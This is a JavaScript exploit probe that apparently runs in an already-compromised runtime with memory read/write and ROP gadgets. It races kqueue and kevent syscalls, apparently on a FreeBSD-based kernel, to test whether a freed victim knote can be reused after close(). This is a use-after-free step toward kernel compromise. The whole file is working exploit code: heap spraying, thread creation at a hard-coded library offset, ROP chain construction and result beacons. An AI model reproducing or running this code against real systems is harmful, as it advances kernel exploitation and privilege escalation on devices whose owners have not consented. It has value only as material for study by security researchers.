// probe417 — does the single victim task survive close?
// Same timing as probe416 (decoys, sleep, victim, sleep, close) but instead of
// aio_submit it arms one kqD 99s knote and polls. If the victim task is pending,
// it reuses the freed victim knote and activates the kqD knote -> pollD > 0.
const SYS = { kqueue: 362, kevent: 363, close: 6, nanosleep: 240, poll: 209 };
const KD = 1024, NTICK = 8;
const P417_BIG = 129;
let decCh = 0, vicCh = 0, vicOri = 0, tsPast = 0, tsLong = 0, evbuf = 0, tsZero = 0;
let sleep50 = 0, sleepV = 0, sleep20 = 0, pbig = 0;
let kqDecoy = -1, kqVictim = -1, kqD = -1;
let armDec = -2, armVic = -2, closeVic = -2, armD = -2, pollD = -2, pollD2 = -2;
const tick = [];
function setTs(addr, sec, frac) { write64(addr, BigInt(sec)); write64(addr + 8, frac); }
function fillPast(base, count, ident0, tsAddr) {
  for (let i = 0; i < count; i++) {
    const b = base + i * 0x20;
    write64(b, BigInt(ident0 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1);
    write32(b + 0xc, 0);
    write64(b + 0x10, tsAddr);
    write64(b + 0x18, 0n);
  }
}
function buildBig() {
  for (let i = 0; i < P417_BIG; i++) {
    write32(pbig + i * 8, 0xffffffff);
    write32(pbig + i * 8 + 4, 0);
  }
}
function makeTick(t) {
  const st = malloc(0x800);
  const param = malloc(0x68);
  const tl = malloc(0x40); const ct = malloc(8); const pt = malloc(8);
  const ev = malloc(0x20);
  const hH = st + 0x400;
  const hb = [];
  hb.push(t.pop_rax); hb.push(t.ret);
  const loop = hb.length;
  hb.push(t.pop_rax); hb.push(SYS.kevent);
  hb.push(t.pop_rdi); hb.push(kqDecoy);
  hb.push(t.pop_rsi); hb.push(0);
  hb.push(t.pop_rdx); hb.push(0);
  hb.push(t.pop_rcx); hb.push(ev);
  hb.push(t.pop_r8); hb.push(1);
  hb.push(t.pop_r9); hb.push(0);
  hb.push(t.syscall_wrapper);
  hb.push(t.pop_rsp); hb.push(hH + loop * 8);
  for (let i = 0; i < hb.length; i++) write64(hH + i * 8, hb[i]);
  write64(param + 0x00, t.pop_rax);
  write64(param + 0x10, st);
  write64(param + 0x18, 0x400);
  write64(param + 0x20, tl);
  write64(param + 0x30, ct);
  write64(param + 0x38, pt);
  tick.push(param);
}
function poc_prepare() {
  decCh = malloc(KD * 0x20);
  vicCh = malloc(0x20);
  vicOri = malloc(0x20);
  tsPast = malloc(16); tsLong = malloc(16); evbuf = malloc(0x20); tsZero = malloc(16);
  sleep50 = malloc(16); sleepV = malloc(16); sleep20 = malloc(16);
  pbig = malloc(P417_BIG * 8);
  setTs(tsPast, -1, 0n);
  setTs(tsLong, 99, 0n);
  write64(tsZero, 0n); write64(tsZero + 8, 0n);
  write64(sleep50, 0n); write64(sleep50 + 8, 50000n);
  write64(sleepV, 0n); write64(sleepV + 8, 200000n);
  write64(sleep20, 0n); write64(sleep20 + 8, 20000000n);
  fillPast(decCh, KD, 0x1000, tsPast);
  fillPast(vicCh, 1, 0x7000, tsPast);
  fillPast(vicOri, 1, 0x7100, tsLong);
  globalThis.POC_ROUNDS = 3;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqDecoy' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqVictim' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqD' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    const lk = Number(t.errno_fn) - OFFSETS.lk_errno;
    const thrNew = lk + 0x1d470;
    if (tick.length === 0) for (let k = 0; k < NTICK; k++) makeTick(t);
    const plan = [];
    for (let k = 0; k < NTICK; k++) plan.push({ address: thrNew, args: [tick[k], 0x68], tag: 'tick' + k });
    plan.push({ rax: SYS.kevent, address: t.syscall_wrapper, args: [kqDecoy, decCh, KD, 0, 0, 0], tag: 'armDec' });
    plan.push({ rax: SYS.nanosleep, address: t.syscall_wrapper, args: [sleep50, 0], tag: 'sleep50' });
    plan.push({ rax: SYS.kevent, address: t.syscall_wrapper, args: [kqVictim, vicCh, 1, 0, 0, 0], tag: 'armVic' });
    plan.push({ rax: SYS.nanosleep, address: t.syscall_wrapper, args: [sleepV, 0], tag: 'sleepV' });
    plan.push({ rax: SYS.close, address: t.syscall_wrapper, args: [kqVictim], tag: 'closeVic' });
    plan.push({ rax: SYS.kevent, address: t.syscall_wrapper, args: [kqD, vicOri, 1, 0, 0, 0], tag: 'armD' });
    plan.push({ rax: SYS.nanosleep, address: t.syscall_wrapper, args: [sleep20, 0], tag: 'sleep20' });
    plan.push({ rax: SYS.kevent, address: t.syscall_wrapper, args: [kqD, 0, 0, evbuf, 1, tsZero], tag: 'pollD' });
    plan.push({ address: t.errno_fn, args: [], tag: 'errno' });
    return plan;
  }
  buildBig();
  return [{ rax: SYS.poll, address: t.syscall_wrapper, args: [pbig, P417_BIG, 0], tag: 'post' },
          { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqD, 0, 0, evbuf, 1, tsZero], tag: 'pollD2' },
          { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) { kqDecoy = num(v[1]); kqVictim = num(v[2]); kqD = num(v[3]); return false; }
  if (R === 1) {
    armDec = num(v[NTICK + 1]); armVic = num(v[NTICK + 3]); closeVic = num(v[NTICK + 5]);
    armD = num(v[NTICK + 6]); pollD = num(v[NTICK + 8]);
    beacon('P417B', `armDec=${armDec}|armVic=${armVic}|close=${closeVic}|armD=${armD}|pollD=${pollD}|kq=${kqDecoy},${kqVictim},${kqD}`);
    return false;
  }
  pollD2 = num(v[2]);
  beacon('P417LATE', `pollD2=${pollD2}`);
  return false;
}
function poc_finish() {
  beacon('P417', `armDec=${armDec}|armVic=${armVic}|close=${closeVic}|armD=${armD}|pollD=${pollD}/${pollD2}`);
}
